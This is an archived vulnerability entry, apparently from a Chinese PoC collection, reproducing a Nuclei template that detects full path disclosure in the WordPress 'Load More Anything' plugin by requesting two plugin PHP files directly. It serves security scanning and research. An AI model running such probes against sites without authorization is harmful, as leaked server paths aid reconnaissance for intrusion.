---
title: 'wp-ajax-load-more-anything-fpd: WordPress Load More Anything - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Load More Anything
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-ajax-load-more-anything-fpd.yaml
biupoc_url: https://poc.biu.life/ti/RGLg4oKsfNLm8Xh8Edsfbl58TK13yCYoUxFLWhvLLRfpRnOTwG7RutLoKpJdVxisZET1Ah1rBU1Fyzn65jIGHErywOaV3Rvd91fYTbqCYI7E8alhr8jVf63_YdIcfCKkPgqrZA
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://wordpress.org/plugins/ajax-load-more-anything/
- https://cve.imfht.com/poc_detail/726ead94f79b13da979a0d82ef9238cd5d7ccc11
- https://s4e.io/tools/wordpress-load-more-anything-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://wpscan.com/vulnerability/51f399bc-e9ca-45cd-a249-181d0ca5e504/
- https://nvd.nist.gov/vuln/detail/CVE-2024-24704
- https://patchstack.com/database/vulnerability/ajax-load-more-anything/wordpress-load-more-anything-plugin-3-3-3-broken-access-control-vulnerability
---

# wp-ajax-load-more-anything-fpd: WordPress Load More Anything - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RGLg4oKsfNLm8Xh8Edsfbl58TK13yCYoUxFLWhvLLRfpRnOTwG7RutLoKpJdVxisZET1Ah1rBU1Fyzn65jIGHErywOaV3Rvd91fYTbqCYI7E8alhr8jVf63_YdIcfCKkPgqrZA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Load More Anything
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

WordPress Plugin Load More Anything files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-ajax-load-more-anything-fpd

info:
  name: WordPress Load More Anything - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Load More Anything files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/ajax-load-more-anything/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/plugins/ajax-load-more-anything"
  tags: wp,wordpress,wp-plugin,fpd,ajax-load-more-anything,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/ajax-load-more-anything/admin/Menu.php"
      - "{{BaseURL}}/wp-content/plugins/ajax-load-more-anything/inc/ald-functions.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "ajax-load-more-anything")'
        condition: and
# digest: 4a0a00473045022100a85820ea8de32229595b9bbec80ec787a0ad29526b650b2765a8a620898f5d5e022057cbbf49299f082ccf7d8a48f006d722189822de83d4750c468c1a84419f7bc1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-ajax-load-more-anything-fpd-wordpress-load-more-anything-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-ajax-load-more-anything-fpd-wordpress-load-more-anything-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-ajax-load-more-anything-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://wordpress.org/plugins/ajax-load-more-anything/
- https://cve.imfht.com/poc_detail/726ead94f79b13da979a0d82ef9238cd5d7ccc11
- https://s4e.io/tools/wordpress-load-more-anything-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://wpscan.com/vulnerability/51f399bc-e9ca-45cd-a249-181d0ca5e504/
- https://nvd.nist.gov/vuln/detail/CVE-2024-24704
- https://patchstack.com/database/vulnerability/ajax-load-more-anything/wordpress-load-more-anything-plugin-3-3-3-broken-access-control-vulnerability
